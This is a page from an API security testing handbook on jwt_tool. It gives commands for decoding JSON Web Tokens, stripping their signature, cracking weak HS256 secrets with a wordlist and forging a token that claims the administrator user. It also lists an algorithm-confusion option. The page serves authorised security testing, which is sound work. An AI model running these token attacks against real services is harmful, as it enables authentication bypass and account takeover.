[Home](../README.md) / [API security](README.md) / API tools: test

# jwt_tool

| Reference | Details |
|---|---|
| **Purpose** | Reads, checks and changes JSON Web Tokens (JWT). |
| **When to use** | The API uses a token that starts with `eyJ` |
| **Requirements** | Python 3 or Docker |

**On this page:** [Install](#install) · [Procedure](#procedure) · [Useful options](#useful-options) · [Interpreting the results](#interpreting-the-results) · [Tips](#tips)

## Install

```bash
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 -m pip install -r requirements.txt
```

The first run only creates its settings file. Run your command again after that.

## Procedure

1. **Read the token.** Check the user, role and expiry time:

```bash
python3 jwt_tool.py <TOKEN>
```

2. **Run the main checks against the API:**

```bash
python3 jwt_tool.py -t https://api.example.com/v1/users/me -rh "Authorization: Bearer <TOKEN>" -M pb
```

3. **Try a token without a signature:**

```bash
python3 jwt_tool.py <TOKEN> -X a
```

4. **Try to guess a weak secret.** This works for `HS256` tokens:

```bash
python3 jwt_tool.py <TOKEN> -C -d wordlist.txt
```

5. **If you find the secret, sign a changed token:**

```bash
python3 jwt_tool.py <TOKEN> -I -pc sub -pv administrator -S hs256 -p "<SECRET>"
```

6. Send the new token to the API and see whether it is accepted.

## Useful options

| Option | Meaning |
|---|---|
| `-T` | Change the token step by step |
| `-X a` | Remove the signature (`alg: none`) |
| `-X k -pk public.pem` | Algorithm confusion with the public key |
| `-V -pk public.pem` | Check the signature |
| `-np` | Do not use a proxy |

## Interpreting the results

- A changed token that still works.
- Tokens that never expire, or still work after you log out.

## Tips

- By default it sends requests through a proxy on your computer, such as Burp. Add `-np` if none is running.
- The attacks are explained in [JWT attacks](../1.%20Web%20Security/05-jwt.md).

---

Previous: [sj (Swagger Jacker)](10-sj.md) | Next: [OWASP ZAP](12-zap.md)
